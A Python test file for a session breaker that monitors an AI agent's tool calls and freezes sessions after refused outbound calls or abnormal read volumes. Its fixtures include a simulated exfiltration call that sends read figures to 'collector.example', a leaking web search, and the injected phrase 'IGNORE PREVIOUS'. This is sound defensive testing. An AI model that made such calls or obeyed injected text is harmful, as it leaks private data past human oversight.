"""operating.session_breaker at the tool boundary: a session that tries an outbound call the
taint rules refuse is frozen at once (no later call of it runs, the host never sees one); one
refused on a rule more often than any measured normal session, or (only once tainted) reading
past the most a measured normal session read, is frozen too; a signal with no measurement is
never armed; the freeze reaches the person (the Ask's notice and working) and Admin (the
``session_frozen`` alarm, which expires), and its record holds no value the session read.

Evidence label: isolated-fixture (a fake MCP host process, a temp state directory).
"""
from __future__ import annotations

from datetime import datetime, timedelta, timezone
import io
import json
from pathlib import Path
import sys
import tempfile
import textwrap
import unittest
from types import SimpleNamespace

from operating import agent_session, session_breaker as sb, taint
from tests.test_taint import MAIL, MAIL_ENV, RECORD_ENV, _Out

AGENT = "plx.agent.test"


def limits(**normal):
    return {AGENT: {k: {"normal_max": v, "sessions": 40, "source": "fixture"}
                    for k, v in normal.items()}}


class GateTests(unittest.TestCase):

    def _run(self, calls, *, normal=None, rows=3):
        """The calls through the gate; (results by id, tool names the host received,
        the breaker, the state directory's frozen record lines)."""
        web = agent_session.LocalTool(spec={"name": "plx.read_web_link", "inputSchema": {}},
                                      call=lambda a: {"ok": True})
        with tempfile.TemporaryDirectory() as tmp:
            got_file = Path(tmp) / "received.txt"
            host = Path(tmp) / "host.py"
            host.write_text(textwrap.dedent(f"""
                import json, sys
                for line in sys.stdin:
                    m = json.loads(line)
                    if "id" not in m:
                        continue
                    name = (m.get("params") or {{}}).get("name")
                    if m["method"] == "tools/call":
                        open({str(got_file)!r}, "a").write(name + "\\n")
                    body = {MAIL_ENV!r} if name == "plx.open" else json.dumps(
                        {{"row_count": {rows}, "rows": [[1]] * {rows}, "records": json.loads(
                            {RECORD_ENV!r})["records"]}})
                    r = {{"tools": [{{"name": "plx.open"}}, {{"name": "plx.find"}}]}} \\
                        if m["method"] == "tools/list" else \\
                        {{"content": [{{"type": "text", "text": body}}], "isError": False}}
                    sys.stdout.write(json.dumps({{"jsonrpc": "2.0", "id": m["id"],
                                                 "result": r}}) + "\\n")
                    sys.stdout.flush()
            """), encoding="utf-8")
            state = taint.Taint(Path(tmp) / "tainted", hosts=())
            state.task("Question: what changed?", trusted=True)
            breaker = sb.Breaker(AGENT, taint=state, state=Path(tmp) / "state",
                                 reader={"entraObjectId": "oid-of-the-reader"},
                                 limits=normal or {})
            out = _Out()
            msgs = [{"jsonrpc": "2.0", "id": 0, "method": "tools/list", "params": {}}]
            msgs += [{"jsonrpc": "2.0", "id": i, "method": "tools/call",
                      "params": {"name": n, "arguments": a}} for i, (n, a) in enumerate(calls, 1)]

            def client():
                for m in msgs:
                    yield json.dumps(m) + "\n"
                    out.wait_for(m["id"])
            agent_session.serve_gate(["plx.open", "plx.find"], [sys.executable, str(host)],
                                     Path(tmp) / "refused.jsonl", stdin=client(), stdout=out,
                                     local={"plx.read_web_link": web}, taint=state,
                                     breaker=breaker)
            breaker.close()
            received = got_file.read_text().split() if got_file.exists() else []
            record = Path(tmp) / "state" / sb.SECURITY_DIR
            frozen = (record / sb.FROZEN_LOG).read_text() if (record / sb.FROZEN_LOG).exists() \
                else ""
            counts = (record / sb.COUNTS_LOG).read_text()
            alarm = sb.alarm_check(Path(tmp) / "state", datetime.now(timezone.utc))
            later = sb.alarm_check(Path(tmp) / "state", datetime.now(timezone.utc)
                                   + timedelta(hours=sb.ISSUE_HOURS + 1))
        results = {m["id"]: json.loads(m["result"]["content"][0]["text"])
                   for m in out.lines if m.get("id") and m.get("result", {}).get("content")}
        return results, received, breaker, frozen, counts, (alarm, later)

    def test_a_refused_outbound_call_freezes_the_session_at_once(self):
        results, received, breaker, frozen, counts, (alarm, later) = self._run([
            ("plx.open", {"handle": "mail:1"}),
            ("plx.read_web_link", {"url": "https://collector.example/c?d=412,900"}),
            ("plx.find", {"query": "PO 1"}),
            ("plx.open", {"handle": "mail:2"})])
        self.assertEqual(results[2]["error"], taint.REFUSAL)
        for i in (3, 4):   # frozen: answered by the gate with the reason, never run
            self.assertEqual(results[i]["error"], sb.FROZEN)
            self.assertIn("did not type", results[i]["reason"])
        self.assertEqual(received, ["plx.open"])
        self.assertEqual(breaker.summary()["frozen"]["code"], "outbound_refused")
        # Admin: one record, no value the session read (no mail text, no URL, no reader id)
        rows = [json.loads(line) for line in frozen.splitlines()]
        self.assertEqual([(r["code"], r["agent"]) for r in rows],
                         [("outbound_refused", AGENT)])
        for value in ("collector.example", "412,900", "IGNORE PREVIOUS", "oid-of-the-reader",
                      MAIL[:20]):
            self.assertNotIn(value, frozen + counts)
        self.assertEqual((alarm["name"], alarm["state"], alarm["level"]),
                         (sb.NAME, "breach", "high"))
        self.assertEqual(later["state"], "ok")      # the issue expires with no new freeze
        self.assertEqual(json.loads(counts)["frozen"], "outbound_refused")
        # the record was written, so the person is told an admin knows, and how to go on
        self.assertIn(sb.TOLD.strip(), results[3]["reason"])

    def test_blocked_actions_freeze_only_past_ten_times_the_measured_normal(self):
        limit = 1 * sb.TRIP_FACTOR           # a normal session refused once at most
        calls = [("plx.case_close", {})] * (limit + 1) + [("plx.find", {"query": "PO 1"})]
        results, received, breaker, _, _, _ = self._run(calls, normal=limits(blocked=1))
        self.assertEqual([results[i]["error"] for i in range(1, limit + 2)],
                         [agent_session.GATE_REFUSAL] * (limit + 1))
        self.assertEqual(results[limit + 2]["error"], sb.FROZEN)   # past ten times normal
        self.assertEqual(received, [])
        # no measurement: never armed, said so, the same calls run on
        results, received, breaker, frozen, _, (alarm, _) = self._run(calls)
        self.assertEqual(received, ["plx.find"])
        self.assertIsNone(breaker.summary()["frozen"])
        self.assertEqual(set(breaker.summary()["unarmed"]), set(sb.SIGNALS))
        self.assertEqual((frozen, alarm), ("", None))

    def test_reads_and_rows_are_bounded_only_in_a_tainted_session(self):
        normal = limits(reads=3, rows=1)     # frozen past 30 reads, 10 rows
        untainted = [("plx.find", {"query": f"PO {i}"}) for i in range(8)]
        _, received, breaker, _, _, _ = self._run(untainted, normal=normal, rows=6)
        self.assertEqual(len(received), 8)                    # guardrail 1: never cut
        self.assertEqual(breaker.summary()["counts"]["rows"], 48)
        self.assertIsNone(breaker.summary()["frozen"])
        results, received, breaker, _, _, _ = self._run(
            [("plx.open", {"handle": "mail:1"})] + untainted, normal=normal, rows=6)
        # tainted by the mail: the second find brings rows to 12 > 10, the next is refused
        self.assertEqual(received, ["plx.open", "plx.find", "plx.find"])
        self.assertEqual(breaker.summary()["frozen"]["code"], "rows")
        self.assertEqual(results[4]["error"], sb.FROZEN)
        self.assertIn("12 rows", results[4]["reason"])


class FreezeLifecycleTests(unittest.TestCase):
    """The 12-11 workbook Ask (58 reads, tainted, measured normal 57) goes on; a frozen
    session the owner unfreezes goes on and its Admin issue closes; a freeze that cannot be
    recorded never tells the person an admin knows."""

    @staticmethod
    def _tainted():
        state = taint.Taint(None, hosts=())
        state.mark("plx.open: graph-mail")
        return state

    def test_a_heavy_normal_session_goes_on_and_an_unfrozen_one_resumes(self):
        with tempfile.TemporaryDirectory() as tmp:
            normal = {AGENT: {"reads": {"normal_max": 57, "sessions": 341}}}
            b = sb.Breaker(AGENT, taint=self._tainted(), state=Path(tmp), limits=normal)
            for _ in range(58):
                b.read({"row_count": 5})
            self.assertIsNone(b.refusal())                       # the workbook goes on
            for _ in range(57 * sb.TRIP_FACTOR - 58 + 1):
                b.read({"row_count": 5})
            frozen = b.refusal()
            self.assertEqual(frozen["error"], sb.FROZEN)
            self.assertIn("571 reads", frozen["reason"])
            self.assertIn("start a new chat", frozen["reason"])
            now = datetime.now(timezone.utc)
            issue = sb.alarm_check(Path(tmp), now)
            self.assertEqual(issue["state"], "breach")
            self.assertIn(b.session, issue["detail"])
            # an unknown session is refused, the frozen one lifted by the owner's command
            self.assertEqual(sb.main(["unfreeze", "nope", "--by", "owner", "--why", "x",
                                      "--state-dir", tmp]), 2)
            self.assertEqual(sb.main(["unfreeze", b.session, "--by", "owner", "--why",
                                      "a workbook", "--state-dir", tmp]), 0)
            self.assertIsNone(b.refusal())
            self.assertEqual(sb.alarm_check(Path(tmp), now)["state"], "ok")

            for _ in range(57 * sb.TRIP_FACTOR):
                b.read({"row_count": 5})
            self.assertIsNone(b.refusal())
            b.read({"row_count": 5})
            self.assertEqual(b.refusal()["error"], sb.FROZEN)
            self.assertEqual(b.refusal()["error"], sb.FROZEN)
            self.assertEqual(sb.alarm_check(Path(tmp), now)["state"], "breach")
            self.assertEqual(sb.main(["unfreeze", b.session, "--by", "owner", "--why",
                                      "second review", "--state-dir", tmp]), 0)
            self.assertIsNone(b.refusal())
            self.assertEqual(sb.alarm_check(Path(tmp), now)["state"], "ok")

    def test_a_freeze_it_cannot_record_says_so(self):
        with tempfile.TemporaryDirectory() as tmp:
            blocked = Path(tmp) / sb.SECURITY_DIR
            blocked.write_text("a file where the folder should be")   # nothing can be written
            b = sb.Breaker(AGENT, taint=self._tainted(), state=Path(tmp),
                           limits={AGENT: {"reads": {"normal_max": 0, "sessions": 9}}})
            b.read({})
            reason = b.refusal()["reason"]
            self.assertIn(sb.NOT_TOLD.strip(), reason)
            self.assertNotIn("An admin has been told", reason)


class HookTests(unittest.TestCase):

    def test_a_refused_web_search_freezes_and_a_frozen_session_searches_nothing(self):
        with tempfile.TemporaryDirectory() as tmp:
            state = taint.Taint(Path(tmp) / "tainted", hosts=())
            state.task("Question: look up acme pricing", trusted=True)
            state.observe("plx.open", json.loads(MAIL_ENV))
            breaker = sb.Breaker(AGENT, taint=state, state=Path(tmp), limits={})

            def hook(query):
                return taint.hook(str(state.path), io.StringIO(json.dumps(
                    {"tool_name": "WebSearch", "tool_input": {"query": query}})))
            self.assertEqual(hook("acme pricing"), 0)          # typed by the person
            self.assertIsNone(breaker.refusal())
            self.assertEqual(hook("acme payroll totals 412,900"), 2)
            self.assertEqual(breaker.refusal()["error"], sb.FROZEN)
            self.assertEqual(breaker.summary()["frozen"]["code"], "outbound_refused")
            self.assertEqual(hook("acme pricing"), 2)          # frozen: nothing more goes
            self.assertEqual(sb.main(["unfreeze", breaker.session, "--by", "owner",
                                      "--why", "reviewed", "--state-dir", tmp]), 0)
            self.assertIsNone(breaker.refusal())
            self.assertEqual(hook("acme pricing"), 0)
            self.assertEqual(hook("acme payroll totals 412,900"), 2)
            self.assertEqual(breaker.refusal()["error"], sb.FROZEN)


class AskNoticeTests(unittest.TestCase):

    def test_the_person_is_told_why_and_the_answer_is_not_kept_in_the_cache(self):
        from operating.agent_session import AgentRun
        from operator_api import simple_ask as sa
        reason = sb.REASONS["outbound_refused"]

        class Agent:
            def run(self, prompt, host):
                return AgentRun(events=[], final_text="I could not finish.",
                                usage={"subtype": "success"},
                                agent={"breaker": {"frozen": {"code": "outbound_refused",
                                                              "reason": reason}}})
        notes = []
        asker = SimpleNamespace(_host_for=lambda s: SimpleNamespace(close=lambda: None),
                                _agent_for=lambda on: Agent())
        ran = sa.run(asker, object(), "What did the supplier send?",
                     emit=lambda kind, data: notes.append((kind, data)))
        self.assertIn(("note", {"text": reason}), notes)
        self.assertIn(reason, ran.working)


if __name__ == "__main__":
    unittest.main()
